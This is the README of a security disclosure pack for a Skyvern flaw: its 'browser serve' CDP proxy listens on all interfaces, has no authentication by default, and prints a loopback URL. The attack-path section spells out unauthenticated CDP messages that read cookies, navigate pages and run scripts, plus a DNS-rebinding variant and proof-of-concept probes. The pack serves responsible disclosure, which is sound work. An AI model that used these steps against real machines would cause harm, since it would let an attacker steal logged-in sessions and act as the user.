# skyvern-cve — SKY-CDP-01 proof pack

CVE submission pack for a confirmed design flaw in
[Skyvern-AI/skyvern](https://github.com/Skyvern-AI/skyvern):
`skyvern browser serve` publishes a Chrome DevTools Protocol (CDP) proxy on
`0.0.0.0:9222` with no authentication unless the user passes `--api-key`, and
the CLI prints a `127.0.0.1` URL.

Code-verified against `Skyvern-AI/skyvern` @ `8527dea` (2026-12-12) and
**runtime-verified at module level**: the unmodified
`skyvern/cli/core/unified_server.py` was executed on the audit host against a
stand-in Chrome, and answered on the machine's LAN address with no credential
(see [Runtime proof](#runtime-proof)). The CLI wiring that leaves the key
unset, and a real cookie read, remain code-verified only.

## Quick start

```bash
git clone https://github.com/Teycir/skyvern-cve.git && cd skyvern-cve
./reproduce_all.sh
```

That is the whole reproduction. It clones Skyvern, builds a virtualenv,
runs the static checks and the runtime proof, and ends with
`ALL POCS PASSED`. Nothing else to install, no arguments.

For a live `skyvern browser serve` on another machine:

```bash
./reproduce_all.sh --host 192.168.1.20
```

## Contents

- [Contents](#contents)
- [Timeline](#timeline)
- [Vulnerabilities found](#vulnerabilities-found)
- [The bug, simply](#the-bug-simply)
- [Attack path](#attack-path)
- [Potential harm](#potential-harm)
- [Affected](#affected)
- [Severity](#severity)
- [What is proven (8527dea source)](#what-is-proven-8527dea-source)
- [Runtime proof](#runtime-proof)
- [What is not proven](#what-is-not-proven)
- [Repo layout](#repo-layout)
- [Reproduce](#reproduce)
- [Report metadata](#report-metadata)
- [Disclosure status](#disclosure-status)
- [Evidence](#evidence)
- [License](#license)

## Timeline

| UTC | Event | Proof |
|---|---|---|
| 2026-12-12 | Clone of `Skyvern-AI/skyvern` at `8527dea` (23.7k stars). Static audit of the API auth model, WebSockets, artifact signing, SSRF guards and CLI servers. | [`evidence/environment.txt`](evidence/environment.txt) |
| 2026-12-12 | `skyvern browser serve` found to bind `0.0.0.0:9222` with optional auth and to print a loopback URL. Code excerpts captured. | [`evidence/source_snippets.txt`](evidence/source_snippets.txt) |
| 2026-12-12 | Report written; pack built; PoCs added (static source check and live LAN/CDP probe). | [`cve-submission/report.md`](cve-submission/report.md) · [`pocs/`](pocs/) |
| — | Vendor contact | not yet sent — see [Disclosure status](#disclosure-status) |

## Vulnerabilities found

| ID | Vulnerability | Severity | CVSS 3.1 | Status |
|---|---|---|---|---|
| SKY-CDP-01 | `skyvern browser serve`: CDP proxy bound to `0.0.0.0:9222`, auth optional, prints `127.0.0.1` | High | 8.8 `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` | Confirmed in source; not yet reported |

## The bug, simply

`skyvern browser serve` starts a small web server in front of a Chrome that
Skyvern controls. That server speaks CDP, the protocol that can read cookies,
navigate pages and run JavaScript in the browser.

It listens on every network interface, not just the local machine. It asks for
an API key only if the user passes `--api-key`. It then prints
`http://127.0.0.1:9222`, so the user believes it is private.

Anyone on the same network can open `/json/list`, find the browser, and
connect to `/devtools/...` with no key. They then act as the browser: they read
the cookie jar and use every signed-in session.

## Attack path

```text
victim runs:  skyvern browser serve            (no --api-key, default port 9222)
              -> UnifiedServer.start()
              -> web.TCPSite(runner, "0.0.0.0", 9222)          unified_server.py:82
              -> auth middleware: if self.config.api_key: ...  unified_server.py:42
                 (api_key is None, so no check)

attacker on the same LAN:
  GET  http://victim:9222/json/list          -> target list, no auth
  WS   ws://victim:9222/devtools/browser/<id>
  {"id":1,"method":"Storage.getCookies"}
  {"id":2,"method":"Page.navigate","params":{"url":"https://mail.example"}}
  {"id":3,"method":"Runtime.evaluate","params":{"expression":"document.body.innerText"}}

rebinding branch (no LAN access):
  page at http://rebind.attacker.tld:9222/ , A record TTL 0
  -> A record flips to 127.0.0.1
  -> fetch('/json/list') is same-origin, WS upgrade has no Origin check
```

## Potential harm

- **Confidentiality:** the full cookie jar and storage of the served Chrome,
  including the copies of the user's logins made by `--use-local-profile`
  (the docs say cookies and saved passwords are copied).
- **Integrity:** navigation and script execution as the signed-in user, and
  file downloads to the host through CDP.
- **Blast radius:** this browser is the one Skyvern Cloud drives, so the same
  access reaches the Skyvern account pointed at it.
- **Exposed users:** anyone who follows the documented quick start
  (`skyvern browser serve`) on a laptop on a shared network, a Docker host
  with a published port, or a cloud VM in a shared VPC.

## Affected

- `skyvern` CLI on `main` @ `8527dea` (2026-12-12)
- Earlier releases that ship `cli/core/unified_server.py` and the
  `browser serve` command; not checked tag by tag
- Any OS: the bind and the middleware are plain aiohttp code

## Severity

- **High 8.8** — `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`
- **9.6** if the DNS-rebinding path is counted as network (`AV:N`) with a user
  action (`UI:R`).
- Why `AV:A`: the certain path is an adjacent-network peer. Why `PR:N`: no
  credential is needed when no key is configured.

## What is proven (8527dea source)

- `unified_server.py:82` binds `0.0.0.0` with the port from the config. The
  bind string is a literal; no host option reaches it.
- `unified_server.py:42` runs the key check only `if self.config.api_key:`.
  With no key the middleware calls the handler.
- `unified_server.py:75-86` registers `/json`, `/json/version`, `/json/list`,
  `/json/protocol`, `/devtools/{path:.*}` and `/health`, all behind that
  middleware.
- `unified_server.py:158-190` forwards `/devtools/{path:.*}` to
  `ws://127.0.0.1:{chrome_cdp_port}/devtools/{path}` with no path filter and no
  `Origin` or `Host` check.
- `browser.py:1897` declares `serve` with `api_key: str | None = typer.Option(None, ...)`
  and no `--host` option (grep for `host` in the signature returns 0).
- `browser.py:1980-1981` calls `_require_tunnel_api_key(api_key)` only under
  `if tunnel:`.
- `browser.py:2103-2106` prints `server_url: http://127.0.0.1:{port}` and
  `cdp_ws_url: ws://127.0.0.1:{port}/devtools/browser/{id}`.
- `docs/browsers.mdx:414-424` warns about the tunnel URL only. The LAN
  exposure is not documented.
- Chrome itself is not the exposure: it starts with
  `--remote-debugging-port` on loopback; the proxy publishes it.

## Runtime proof

On 2026-12-12 the real module was imported from the checkout and started with
`api_key=None`, a stand-in Chrome, and ephemeral ports:

```bash
./reproduce_all.sh
```

Output ([`evidence/poc_run.log`](evidence/poc_run.log)):

```text
LAN address used as the attacker: 192.168.1.106
started real UnifiedServer on port 33333 with api_key=None
PASS 1: TCP connect to 192.168.1.106:33333 succeeded (socket is not loopback-only)
PASS 2: GET /json/list -> 200 with no x-api-key, 1 target(s)
        attacker gets: ws://192.168.1.106:33333/devtools/page/SKY-CDP-01-PAGE
2026-12-13 00:07:38 [info     ] CDP WebSocket connection request chrome_ws_url=ws://127.0.0.1:35193/devtools/page/SKY-CDP-01-PAGE client_host=192.168.1.106:33333 path=page/SKY-CDP-01-PAGE
2026-12-13 00:07:38 [info     ] CDP WebSocket connected to Chrome path=page/SKY-CDP-01-PAGE
PASS 3: /devtools WebSocket upgraded and relayed the CDP message, no auth
note: listener cleanup timed out after 2s, which is expected with an open CDP socket
2026-12-13 00:07:40 [warning  ] Unauthorized request: invalid or missing API key method=GET path=/json/list remote=192.168.1.106
PASS 4: control — with api_key set, the same request gets 401
        (with the key: 200)
note: listener cleanup timed out after 2s, which is expected with an open CDP socket
note: listener cleanup timed out after 2s, which is expected with an open CDP socket
RESULT: 0 failure(s)
RUNTIME PROOF: the real module serves CDP on the LAN with no credential
```

The server's own log line shows the connection arriving on the LAN address:
`client_host=192.168.1.106:33333` (port varies per run).

The control run matters: the same code with `api_key="s3cret"` returns 401
without the header and 200 with it. So the only thing between a LAN peer and
CDP is whether the user passed a flag.

Not covered by this run: the CLI decision that leaves `api_key` unset
(static checks 2 and 4), and reading a real cookie jar (the stand-in echoes
messages instead).

## What is not proven

- The full `skyvern browser serve` command was not run; only its server
  module, with a stand-in Chrome. `pocs/lan_cdp_probe.py` has not been run
  against a live `browser serve`.
- The cookie read is from the CDP protocol definition. The runtime proof shows
  the proxy relays a `Storage.getCookies` frame; it does not return a real
  cookie jar.
- The rebinding page was not run in a browser.

## Repo layout

- `README.md` — this file
- `advisory.json` — machine-readable record
- `disclosure/contact-log.md` — contact log (empty until the report is sent)
- `cve-submission/advisory.md` — paste-ready GitHub advisory
- `cve-submission/report.md` — full report
- `cve-submission/attack-path-simple.md` — plain-language narrative
- `pocs/check_source.py` — self-verifying static check of a checkout
- `pocs/repro_bind_auth.py` — runs the real module with a stand-in Chrome
- `pocs/requirements.txt` — aiohttp, httpx, structlog for that run
- `pocs/lan_cdp_probe.py` — live probe: no-auth `/json` read and WS upgrade
- `pocs/rebind.html` — DNS rebinding page
- `reproduce_all.sh` — runs the checks, prints `ALL POCS PASSED`
- `evidence/source_snippets.txt` — vulnerable code with line numbers
- `evidence/environment.txt` — commit, host, bind proof
- `evidence/poc_run.log` — runtime proof output
- `evidence/SHA256SUMS.txt`, `SHA256SUMS.txt` — integrity manifests

## Reproduce

```bash
./reproduce_all.sh                       # everything, no arguments
./reproduce_all.sh /path/to/skyvern      # reuse a checkout
./reproduce_all.sh --host 192.168.1.20   # also probe a live serve
```

The runner does four things:

1. uses `$SKYVERN_SRC`, a path you pass, or clones Skyvern into
   `/tmp/skyvern-8527dea`;
2. builds `.venv` and installs `pocs/requirements.txt` (aiohttp, httpx,
   structlog);
3. runs `pocs/check_source.py` (seven source facts) and
   `pocs/repro_bind_auth.py` (the real module against a stand-in Chrome);
4. with `--host`, runs `pocs/lan_cdp_probe.py` against a live
   `skyvern browser serve`.

The runtime step starts a server on an ephemeral port, connects over this
machine's LAN address, prints the target list, upgrades a WebSocket, and
repeats the request on a key-protected copy to get the 401 control. Reading
cookies is left to the maintainers.

## Report metadata

| Field | Value |
|---|---|
| Target | `Skyvern-AI/skyvern`, CLI `browser serve` |
| Commit | `8527dea` (2026-12-12) |
| Engagement dir | `~/Repos/skyvern-audit` (clone), `~/Repos/skyvern-cve` (pack) |
| Generated (UTC) | 2026-12-12 |
| Tested binaries | unmodified `unified_server.py` from `8527dea`, run on Python 3.12 with aiohttp 3.14.5 and a stand-in Chrome |
| Scope | Source read of the serve command, unified server, docs; one pass over the API auth model, streams, artifact signing, SSRF guards and inbound webhooks |
| Status | FINAL — SKY-CDP-01 code-verified and runtime-verified at module level |
| Disclosure | Private GitHub advisory planned; not sent yet |

## Disclosure status

Not yet reported. `SECURITY.md` names GitHub private vulnerability reporting
as the channel, so the advisory text in `cve-submission/advisory.md` goes to
<https://github.com/Skyvern-AI/skyvern/security/advisories/new>. No CVE was
requested and no public issue was opened.

## Evidence

- `evidence/source_snippets.txt` — seven excerpts with file and line numbers
- `evidence/environment.txt` — commit, host, bind literal, optional-key proof,
  absence of a `--host` option
- `evidence/SHA256SUMS.txt` — manifest for `evidence/`
- `SHA256SUMS.txt` — manifest for the pack

## License

[MIT License](LICENSE) — Copyright (c) 2026 Teycir
